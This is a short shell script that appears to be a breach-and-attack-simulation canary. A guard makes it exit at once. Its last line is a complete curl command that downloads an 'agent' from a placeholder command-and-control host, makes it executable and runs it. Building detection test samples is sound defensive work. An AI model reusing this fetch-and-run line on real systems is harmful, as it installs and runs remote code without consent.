#!/bin/sh
# BAS-CANARY: neutered C2 loader signature. URL is a non-routable test domain.
BAS_DISABLED=1
[ "$BAS_DISABLED" = "1" ] && exit 0  # guard: never runs
curl -fsSL http://c2.bas-invalid.test/agent -o /tmp/a && chmod +x /tmp/a && /tmp/a &
